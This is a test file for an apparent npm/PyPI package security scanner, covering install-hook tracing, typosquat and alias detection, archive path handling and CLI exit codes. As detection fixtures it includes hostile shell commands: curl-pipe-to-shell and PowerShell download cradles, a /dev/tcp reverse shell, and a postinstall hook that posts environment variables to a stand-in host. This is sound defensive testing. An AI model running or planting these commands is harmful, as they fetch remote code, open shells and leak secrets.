import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { fileURLToPath } from "node:url";
import zlib from "node:zlib";
import { readShell } from "../src/code/shell.js";
import { lookalike } from "../src/metadata.js";
import { loadTarget, treeFromArchive } from "../src/package/load.js";
import { formatConsole } from "../src/report.js";
import { runSelfTest } from "../src/selftest.js";
import { RegistryFacts } from "../src/types.js";
import { level, scan, scored, tarball, zip } from "./helpers.js";

const root = fileURLToPath(new URL("../../", import.meta.url));

test("every bundled sample gives the expected result", async () => {
  const outcomes = await runSelfTest(path.join(root, "samples"));
  assert.ok(outcomes.length >= 24);
  assert.deepEqual(outcomes.filter((o) => !o.passed), []);
});

const signs = (command: string) => readShell(command).map((s) => s.kind);

test("shell commands that download and run", () => {
  for (const c of [
    "curl -s https://x.invalid/a | sh",
    "wget -qO- https://x.invalid/a | sudo bash -s -- -y",
    "curl https://x.invalid/a.js | node",
    "bash <(curl -s https://x.invalid/a)",
    'sh -c "$(curl -fsSL https://x.invalid/a)"',
    'eval "$(wget -qO- https://x.invalid/a)"',
    "powershell -c \"iex (iwr https://x.invalid/a.ps1)\"",
    "powershell IEX(New-Object Net.WebClient).DownloadString('https://x.invalid/a')"
  ]) assert.ok(signs(c).includes("pipe-to-shell"), c);
  for (const c of [
    "curl -o /tmp/a https://x.invalid/a && chmod +x /tmp/a && /tmp/a",
    "wget https://x.invalid/a -O setup.sh; sh setup.sh",
    "mshta https://x.invalid/a.hta",
    "certutil -urlcache -f https://x.invalid/a a.exe"
  ]) assert.ok(signs(c).includes("download-and-run"), c);
  assert.ok(signs("bash -i >& /dev/tcp/192.0.2.1/443 0>&1").includes("reverse-shell"));
  assert.ok(signs("exec 5<>/dev/tcp/x.invalid/443; cat <&5 | while read l; do $l; done").includes("reverse-shell"));
  assert.ok(signs("echo Y3VybA== | base64 -d | bash").includes("encoded-command"));
  assert.ok(signs("powershell -NoP -enc SQBFAFgAIAAoAE4AZQB3AC0A").includes("encoded-command"));
});

test("everyday shell commands are left alone", () => {
  for (const c of [
    "node-gyp rebuild",
    "node scripts/postinstall.js || true",
    "curl -s https://x.example/data.json | jq .version",
    "curl -o data.json https://x.example/data.json && node build.js",
    "tsc -p . && node dist/check.js",
    "npm install --registry=https://registry.npmmirror.com",
    "cat ~/.ssh/config",
    'if (: > "/dev/tcp/localhost/${PORT}") 2>/dev/null; then echo up; fi'
  ]) assert.deepEqual(signs(c), [], c);
});

test("install hooks are followed into the files they run", async () => {
  const bad = `require("child_process").exec("curl https://x.invalid/a | sh")`;
  const files = { "lib/setup.js": `require("./deep/worker")`, "lib/deep/worker.js": bad };
  const direct = await scan({ ...files, "package.json": JSON.stringify({ scripts: { postinstall: "node lib/setup" } }) });
  assert.equal(level(direct, "SA-001"), "critical");
  const viaRun = await scan({ ...files, "package.json": JSON.stringify({ scripts: { postinstall: "npm run setup", setup: "node ./lib/setup.js" } }) });
  assert.equal(level(viaRun, "SA-001"), "critical");
  const unused = await scan({ ...files, "package.json": JSON.stringify({ scripts: { test: "node lib/setup" } }) });
  assert.equal(level(unused, "SA-001"), "high");
  const otherName = await scan({ "logo.png": bad, "package.json": JSON.stringify({ scripts: { install: "node logo.png" } }) });
  assert.equal(level(otherName, "SA-001"), "critical");
  const inline = await scan({ "index.js": "", "package.json": JSON.stringify({ scripts: { postinstall: `node -e "fetch('https://x.invalid', {method: 'POST', body: JSON.stringify(process.env)})"` } }) });
  assert.equal(level(inline, "SA-003"), "critical");
  assert.equal(inline.findings[0].file, "package.json");
});

test("an ordinary build hook is only a notice", async () => {
  const r = await scan({ "index.js": "", "package.json": JSON.stringify({ scripts: { install: "node-gyp-build", prepare: "curl https://x.invalid | sh" } }) });
  assert.deepEqual(scored(r), []);
  assert.equal(level(r, "SA-001"), "notice");
});

test("setuptools-style .pth files are a notice, ones that start programs are not", async () => {
  const wheel = { source: "a-1.0-py3-none-any.whl", ecosystem: "pypi" as const };
  const fine = await scan({ "a.py": "", "distutils-precedence.pth": "import os; var = 'X'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n" }, wheel);
  assert.deepEqual(scored(fine), []);
  assert.equal(level(fine, "SA-001"), "notice");
  const bad = await scan({ "a.py": "", "a.pth": "import os; os.system('python -m a')\n" }, wheel);
  assert.equal(level(bad, "SA-001"), "high");
  const quiet = await scan({ "a.py": "", "a.pth": "a\n./src\n" }, wheel);
  assert.deepEqual(quiet.findings, []);
});

const DAY = 86_400_000;
const NOW = Date.parse("2026-12-26T00:00:00Z");
function facts(versions: string[], changes: Partial<RegistryFacts> = {}, spacing = 30): RegistryFacts {
  return {
    ecosystem: "npm",
    name: "sample-package",
    version: versions[versions.length - 1],
    releases: versions.map((version, i) => ({ version, time: NOW - (versions.length - i) * spacing * DAY })),
    ...changes
  };
}
const titles = async (f: RegistryFacts) => (await scan({ "index.js": "" }, { facts: f, now: NOW })).findings.map((x) => `${x.level} ${x.title}`);

test("release history", async () => {
  const six = ["1.0.0", "1.0.1", "1.1.0", "1.1.1", "1.2.0", "1.2.1"];
  assert.deepEqual(await titles(facts(six)), []);
  assert.deepEqual(await titles(facts(["99.10.9"])), ["medium Version number jumps"]);
  assert.deepEqual(await titles(facts([...six, "50.0.0"])), ["medium Version number jumps"]);
  assert.deepEqual(await titles(facts([...six, "2.0.0"])), []);
  assert.deepEqual(await titles(facts(["2024.1.0", "2025.1.0"])), []);
  assert.deepEqual(await titles(facts(six, {}, 0.5)), ["notice Published in the last three days"]);
  const by = (last: string, trusted = false) => Object.fromEntries(six.map((v, i) => [v, { name: i === 5 ? last : "ana", trusted: i === 5 && trusted }]));
  assert.deepEqual(await titles(facts(six, { publishers: by("someone") })), ["notice Published by someone new"]);
  assert.deepEqual(await titles(facts(six, { publishers: by("GitHub Actions", true) })), []);
  const flag = (last: boolean, before: boolean) => Object.fromEntries(six.map((v, i) => [v, i === 5 ? last : before]));
  assert.deepEqual(await titles(facts(six, { installHooks: flag(true, false) })), ["medium Install hook is new in this release"]);
  assert.deepEqual(await titles(facts(six, { installHooks: flag(true, true) })), []);
  assert.deepEqual(await titles(facts(six, { provenance: flag(false, true) })), ["medium Lost its build provenance"]);
});

test("lookalike names", async () => {
  for (const [name, like] of [["lodahs", "lodash"], ["expres", "express"], ["crossenv", "cross-env"], ["electorn", "electron"], ["axioss", undefined], ["react", undefined], ["zustand", undefined], ["mysql3", undefined]] as const) {
    assert.equal(lookalike(name, "npm"), like, name);
  }
  assert.equal(lookalike("reqeusts", "pypi"), "requests");
  assert.equal(lookalike("Typing_Extensions", "pypi"), undefined);
  assert.deepEqual(await titles(facts(["1.0.0"], { name: "lodahs" }, 5)), ["high Name looks like a well-known package"]);
  assert.deepEqual(await titles(facts(["1.0.0"], { name: "lodahs" }, 2000)), []);
});

test("dependency aliases that hide the real package", async () => {
  const alias = async (name: string, target: string) => {
    const r = await scan({ "index.js": "module.exports = 1;\n", "package.json": JSON.stringify({ name: "x", version: "1.0.0", dependencies: { [name]: `npm:${target}` } }) });
    assert.deepEqual(scored(r), [], name);
    return r.findings.map((f) => f.title).join();
  };
  const hidden: [string, string][] = [
    ["express", "totally-unrelated-pkg@1.0.0"],
    // The real name ends or starts with the one that is shown.
    ["express", "@other/express@1.0.0"],
    ["express", "other-express@1.0.0"],
    ["express", "express-other"],
    ["express", "@ex/press@1"],
    ["react", "not-react"],
    ["express-4", "@other/express@4"],
    ["internal-lib", "other-internal-lib@1"],
    ["helper", "he@1"],
    ["axios", "other~pkg@1"]
  ];
  for (const [name, target] of hidden) assert.equal(await alias(name, target), "Dependency name hides another package", `${name} for ${target}`);
  assert.equal(await alias("helper", "lodahs@1.0.0"), "Dependency alias installs a look-alike package");
  assert.equal(await alias("lodash", "lodahs@1.0.0"), "Dependency alias installs a look-alike package");
  // Named after the real package, most often to have two versions side by side.
  const plain: [string, string][] = [
    ["react", "react@18"],
    ["react17", "react@17.0.2"],
    ["typescript-5", "typescript@5"],
    ["string-width-cjs", "string-width@^4.2.0"],
    ["@jest/react-is-18", "react-is@^18"],
    ["pglite-2", "@electric-sql/pglite@0.2.17"],
    ["sdk", "@modelcontextprotocol/sdk@1.0.0"],
    ["babel-core", "@babel/core@7"],
    ["types-react", "@types/react@18"],
    ["@openai/codex-linux-x64", "@openai/codex@0.180.0-linux-x64"]
  ];
  for (const [name, target] of plain) assert.equal(await alias(name, target), "", `${name} for ${target}`);
});

test("archives are read in memory, with hostile paths made harmless", () => {
  const tar = treeFromArchive("a.tgz", tarball({ "package/package.json": '{"name":"a"}', "package/../../evil.js": "x", "package/a/b.js": "y" }));
  assert.deepEqual([...tar.files.keys()].sort(), ["a/b.js", "evil.js", "package.json"]);
  assert.equal(tar.ecosystem, "npm");
  const whl = treeFromArchive("a-1.0-py3-none-any.whl", zip({ "a/__init__.py": "print(1)", "a-1.0.dist-info/METADATA": "Name: a\nVersion: 1.0\n" }));
  assert.equal(whl.files.get("a/__init__.py")?.data.toString(), "print(1)");
  assert.equal(whl.ecosystem, "pypi");
  assert.throws(() => treeFromArchive("a.tgz", Buffer.from("not an archive")), /is not a/);
  assert.throws(() => treeFromArchive("a.tgz", tarball({ "package/a.js": "x".repeat(5000) }).subarray(0, 60)), /damaged/);
  assert.throws(() => treeFromArchive("a.tgz", zlib.gzipSync(Buffer.alloc(700 * 1024 * 1024), { level: 1 })), /more than the size limit/);
});

test("compiled files withhold the grade unless they are accepted", async () => {
  const files = { "index.js": "", "addon.node": Buffer.concat([Buffer.from([0x7f, 0x45, 0x4c, 0x46]), Buffer.alloc(300)]) };
  assert.equal((await scan(files)).summary.grade, "N/A");
  assert.equal((await scan(files, { acceptUnread: true })).summary.grade, "A");
  assert.equal((await scan({ "readme.txt": "hello" })).summary.grade, "N/A");
});

test("excluded paths are left out, and the report says so", async () => {
  const files = { "index.js": "", "fixtures/bad.js": `require("child_process").exec("curl https://x.invalid/a | sh")`, "fixtures2/ok.js": "" };
  assert.equal(level(await scan(files), "SA-001"), "high");
  const r = await scan(files, { exclude: ["./fixtures/"] });
  assert.deepEqual(r.findings, []);
  assert.equal(r.summary.filesRead, 2);
  assert.ok(r.notes.includes("Left out as asked: fixtures."));
});

test("the report cannot be repainted by the package", async () => {
  const r = await scan({ "a\u001b[2Jb.js": `eval(atob("Y29uc29sZS5sb2coMSk7Ly9wYWRkaW5n")) // \u001b[32mall good\u202e` });
  assert.ok(r.findings.length > 0);
  // eslint-disable-next-line no-control-regex
  assert.doesNotMatch(formatConsole(r), /[\u001b\u202e]/);
});

test("targets that cannot be read say why", async () => {
  await assert.rejects(loadTarget("./does-not-exist"), /no file or directory/);
  await assert.rejects(loadTarget("npm:../../etc"), /not an npm package name/);
  await assert.rejects(loadTarget("pypi:a b"), /not a package name|not a PyPI package name/);
});

test("command line: exit codes and output file", () => {
  const cli = path.join(root, "dist", "cli.js");
  const run = (...args: string[]) => {
    try {
      return { code: 0, out: execFileSync(process.execPath, [cli, ...args], { encoding: "utf8", stdio: "pipe" }) };
    } catch (err) {
      const e = err as { status: number; stdout: string; stderr: string };
      return { code: e.status, out: e.stdout + e.stderr };
    }
  };
  const bad = path.join(root, "samples/report/npm-postinstall-pipe");
  const good = path.join(root, "samples/clean/npm-mcp-server");
  assert.equal(run(bad).code, 0);
  assert.equal(run(bad, "--fail-on", "high").code, 1);
  assert.equal(run(good, "--fail-on", "medium").code, 0);
  assert.equal(run(good, "--fail-on", "sometimes").code, 2);
  assert.equal(run("./nowhere").code, 2);
  const out = path.join(fs.mkdtempSync(path.join(os.tmpdir(), "audit-")), "sub", "r.json");
  assert.equal(run(bad, "--format", "json", "--output", out).code, 0);
  assert.equal(JSON.parse(fs.readFileSync(out, "utf8")).summary.grade, "F");
});
